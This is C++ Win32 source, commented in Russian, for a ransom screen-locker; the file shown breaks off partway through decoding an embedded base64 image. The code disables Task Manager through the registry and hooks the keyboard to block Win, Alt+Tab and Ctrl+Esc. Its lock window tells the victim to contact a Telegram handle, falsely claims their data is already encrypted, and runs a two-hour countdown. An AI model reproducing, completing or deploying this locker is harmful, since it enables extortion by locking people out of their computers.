#include <windows.h>
#include <gdiplus.h>
#include <string>
#include <vector>
#include <cwchar>
#include <shlwapi.h>
#include <wincrypt.h>

#pragma comment(lib, "Gdiplus.lib")
#pragma comment(lib, "Shlwapi.lib")
#pragma comment(lib, "Crypt32.lib")

using namespace Gdiplus;

HWND hMainWnd, hEdit, hLabel, hTimerLabel, hBtn, hInfo1, hInfo2;
int secondsLeft = 7200;
bool unlocked = false;
bool showIntro = true;
HBRUSH hBgBrush;
GdiplusStartupInput gdiplusStartupInput;
ULONG_PTR gdiplusToken;
Image* eyeImage = nullptr;
HHOOK hKeyboardHook;

// --- ВСТАВЬ СЮДА СВОЙ КОД КАРТИНКИ ---
const char* base64Image = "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AAAAAAAAAAAAAAAAAAAAAAAATygAAAE8oAE8oAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAVBW3bz455LW7uPAKQAAAAAAAAAAAAATEcnCa+Ezfn/LEfsCgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAXOr0ltHq8mDJMTfHPEzC34BAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAALjRaW2t1mPT45iL5Ldscg//Z"; 

// Функция для перехвата клавиш
LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        KBDLLHOOKSTRUCT* pKey = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            // Блокируем Win, Alt+Tab, Ctrl+Esc
            if (pKey->vkCode == VK_LWIN || pKey->vkCode == VK_RWIN) return 1;
            if (pKey->vkCode == VK_TAB && (GetAsyncKeyState(VK_MENU) & 0x8000)) return 1;
            if (pKey->vkCode == VK_ESCAPE && (GetAsyncKeyState(VK_CONTROL) & 0x8000)) return 1;
        }
    }
    return CallNextHookEx(hKeyboardHook, nCode, wParam, lParam);
}

void DisableTaskManager() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD val = 1;
        RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (const BYTE*)&val, sizeof(val));
        RegCloseKey(hKey);
    }
}

void EnableTaskManager() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD val = 0;
        RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (const BYTE*)&val, sizeof(val));
        RegCloseKey(hKey);
    }
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
    case WM_CREATE: {
        hLabel = CreateWindowW(L"STATIC", L"Ваш виндовс был заблокирован !", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hInfo1 = CreateWindowW(L"STATIC", L"Пишите в телеграм @lolpopsqueen", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hInfo2 = CreateWindowW(L"STATIC", L"Попытки обхода не работают, ваши данные уже зашифрованы.", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hTimerLabel = CreateWindowW(L"STATIC", L"Осталось: 02:00:00", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hEdit = CreateWindowW(L"EDIT", L"", WS_CHILD | WS_BORDER | ES_PASSWORD | ES_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hBtn = CreateWindowW(L"BUTTON", L"Разблокировать", WS_CHILD | BS_PUSHBUTTON, 0, 0, 0, 0, hwnd, (HMENU)1, NULL, NULL);

        HFONT hFontBig = CreateFontW(40, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
        HFONT hFontMid = CreateFontW(24, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
        HFONT hFontSmall = CreateFontW(20, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");

        SendMessage(hLabel, WM_SETFONT, (WPARAM)hFontBig, TRUE);
        SendMessage(hInfo1, WM_SETFONT, (WPARAM)hFontMid, TRUE);
        SendMessage(hInfo2, WM_SETFONT, (WPARAM)hFontSmall, TRUE);
        SendMessage(hTimerLabel, WM_SETFONT, (WPARAM)hFontMid, TRUE);
        SendMessage(hEdit, WM_SETFONT, (WPARAM)hFontSmall, TRUE);
        SendMessage(hBtn, WM_SETFONT, (WPARAM)hFontSmall, TRUE);
        
        DisableTaskManager();
        hKeyboardHook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboardProc, GetModuleHandle(NULL), 0);

        SetTimer(hwnd, 1, 1000, NULL);
        SetTimer(hwnd, 3, 3000, NULL);

        DWORD imgSize = 0;
        if (CryptStringToBinaryA(base64Image, 0, CRYPT_STRING_BASE64, NULL, &imgSize, NULL, NULL)) {
            BYTE* imgData = new BYTE[imgSize];
            if (CryptStringToBinaryA(base64Image, 0, CRYPT_STRING_BASE64, imgData, &imgSize, NULL, NULL)) {
